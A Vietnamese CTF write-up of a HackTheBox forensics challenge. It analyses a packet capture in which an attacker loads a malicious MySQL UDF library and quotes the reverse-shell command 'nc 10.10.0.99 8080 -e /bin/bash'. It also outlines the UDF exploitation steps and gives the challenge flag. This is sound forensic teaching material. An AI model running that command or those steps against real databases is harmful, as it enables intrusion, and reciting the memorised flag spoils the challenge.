---
title: "Endpoint"
description: "E Corp's sinister control over society through the chemical compound \"EverLast\" must be stopped. Analyze the provided network traffic capture file to uncover..."
pubDate: 2026-04-01
lang: vi
category: writeup
ctf: "HTB Forensics"
difficulty: "Easy"
tags:
  - "Writeup"
  - "Forensics"
  - "HTB"
  - "Easy"
cover: "/images/covers/htb.jpg"
---

### 1. Analysis
* **Given:** một file pcap tên `capture.pcap`.
* **Description:** Sự độc tài của E Corp lên xã hội thông qua hợp chất hóa học "EverLast" phải bị ngăn chặn. Hãy phân tích file lưu lượng mạng được cung cấp để tìm ra thông tin quan trọng ẩn trong payload độc hại. Nhiệm vụ của bạn là trích xuất các chi tiết cốt lõi, bao gồm một callback endpoint được dùng trong nhiều nhiệm vụ phát tán EverLast, để giúp phe kháng chiến phá vỡ sự kìm kẹp của tập đoàn này.
* **Hints:**   
    * Không có gợi ý

### 2. Investigation
#### YOURRRR SQL
Đề cho ta một file pcap, mở bằng `Wireshark` để kiểm tra.

Bài này khá dễ phân tích vì nó chỉ có duy nhất 1 `TCP stream` như sau:

![](/images/posts/endpoint/2026-03-31_23-36.png)
![](/images/posts/endpoint/2026-03-31_23-45.png)

Đầu tiên, attacker hack vào `MariaDB` bằng `mysql_native_password`. Sau khi có quyền truy cập, attacker chạy một số lệnh `sql`:
1. Xóa bảng tên `xQGgYA` nếu đã tồn tại trước đó
2. Tạo một bảng mới tên `xQGgYA`, bảng này chỉ có 1 cột `qza` với kiểu dữ liệu `varchar(255) NOT NULL`
3. Sau đó attacker bắt đầu insert các giá trị vào cột đó
4. Dùng `FROM_BASE64` để decode chuỗi base64, rồi `CONCAT` chúng với `SEPARATOR ''` để nối toàn bộ các giá trị đã insert trong bảng `xQGgYA`
5. Lưu dữ liệu sau khi nối ra file `/usr/lib/mysql/plugin/lvg6H1g.so'`. Tại sao lại là `/usr/lib/mysql/plugin`? Vì `plugin` là thư mục duy nhất mà `MySQL` cấp quyền để load thư viện ngoài (plugin).
6. Attacker dùng `CREATE FUNCTION do_system RETURNS INTEGER SONAME 'lvg6H1g.so'` để biến file `.so` thành một hàm thực sự tên `do_system`. Kỹ thuật này gọi là **UDF Exploitation** (User Defined Function Exploitation). Bạn có thể đọc thêm về nó tại đây: [MySQL UDF Exploitation](https://www.exploit-db.com/docs/english/44139-mysql-udf-exploitation.pdf?rss)
7. Chạy `do_sytem` với tham số `nc 10.10.0.99 8080 -e /bin/bash`, khả năng là để tạo reverse shell tới IP `10.10.0.99`, port `8080`.
    
Ta thấy rõ các chuỗi base64 trong `VALUES` được insert vào `xQGgYA` rất khả nghi, ở đây ta có thể dùng lệnh `tshark` để trích xuất các giá trị đó rồi decode:

```bash
tshark -r capture.pcap -Y 'mysql.query contains "INSERT INTO
"' -T fields -e mysql.query | grep -ioP 'VALUES\s*\(\K.*?(?=\))' > output.txt
```
Sau khi có file `output.txt`, ta dùng `CyberChef` để decode:

![](/images/posts/endpoint/2026-04-01_00-00.png)

Kết quả ra một file `ELF`, lưu file về máy để phân tích tiếp. Mình đặt tên file là `malware` rồi dùng `strings` để kiểm tra:

![](/images/posts/endpoint/2026-03-26_21-33.png)

Trông giống một chuỗi Base64, decode ra là có flag.

## 3. Solution
1. **Kết quả:** Flag là `HTB{chunk5_4nd_udf_f0r_br34kf457}`
